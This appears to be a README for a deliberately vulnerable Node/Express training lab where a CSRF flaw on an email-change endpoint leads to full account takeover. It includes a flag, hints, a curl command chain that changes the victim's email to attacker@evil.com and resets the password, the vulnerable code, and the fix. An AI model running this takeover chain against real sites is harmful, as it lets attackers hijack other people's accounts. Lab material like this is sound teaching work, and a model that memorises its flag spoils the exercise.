# Account Takeover — Hard (CSRF on Email Change)

**Category:** 01-auth (Login/Signup)
**Stack:** Node.js / Express
**Difficulty:** Hard — both earlier bugs are fixed; this one needs no password at all

## Real-World Context

CSRF on sensitive account-settings endpoints (email change, security questions) leading to full account takeover shows up repeatedly among HackerOne's highest-rated reports of all time. It's a favorite precisely because it needs no credentials — just getting a logged-in victim to load a page.

## Objective

The account-settings email-change endpoint has no CSRF protection. Use a real, working CSRF proof-of-concept to change a "victim's" email to one you control, then use "Forgot password" to fully take over the account.

Flag: `FLAG{csrf_email_change_hard_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 9003
```
Visit `http://localhost:9003/simulate-victim-session` first to establish a stand-in "logged in victim" session (avoids needing a full login UI just to set the scene) — then `/account` to see the settings page.

A real, working CSRF PoC page is included: `csrf-poc.html`. Open it in a browser **in the same browser profile** as the simulated victim session (so the cookie is present) to see the attack fire for real, exactly like a genuine malicious page would.

## Tools to Use

- **Burp Suite** — capture the `/account/change-email` request and note there's no CSRF token anywhere in it — a strong signal on its own. Burp's "Engagement tools → Generate CSRF PoC" can also build this same kind of page automatically from a captured request.
- **curl** with `-b` (a saved cookie jar) — the network-level effect of a browser auto-attaching a victim's cookie to a cross-site request is identical to sending that same request yourself with their cookie, which is exactly what's shown below.

## Hints

1. Establish a victim session, confirm the current email via `/whoami-email`.
2. Look at what `/account/change-email` actually requires: a cookie, and... what else? Compare that to what a real sensitive action (changing your login email) probably should require.
3. Since it's a plain POST gated only by an ambient cookie, anything that can make your browser send a POST to that URL — including a form on a totally unrelated site — can trigger it.
4. Once the email is changed to something you control, you know exactly what to do next.

## Curl Hints

```bash
curl -c victim.txt http://localhost:9003/simulate-victim-session -o /dev/null
curl -b victim.txt http://localhost:9003/whoami-email

# The CSRF itself — same effect as a victim's browser auto-attaching
# their cookie to a cross-site POST from a malicious page:
curl -b victim.txt -X POST http://localhost:9003/account/change-email -d "newEmail=attacker@evil.com"

curl -b victim.txt http://localhost:9003/whoami-email   # now shows attacker@evil.com

# Complete the takeover:
curl -X POST http://localhost:9003/forgot-password -d "email=attacker@evil.com"
# check server console for the reset token
curl -X POST http://localhost:9003/reset-password -d "token=<token>&newPassword=fully-owned-now"
```

## What's Actually Happening

```js
app.post('/account/change-email', (req, res) => {
  // 🚨 only checks the session cookie — no CSRF token, no current
  // password required to confirm it's really the account owner asking
  ...
});
```
Real fix: require a CSRF token (a value tied to the session, included in the legitimate form, that a cross-site attacker can't read or guess) on every state-changing request, and require re-authentication (current password, or a confirmation code) for especially sensitive changes like the account's registered email — even if the request does carry a valid session cookie.
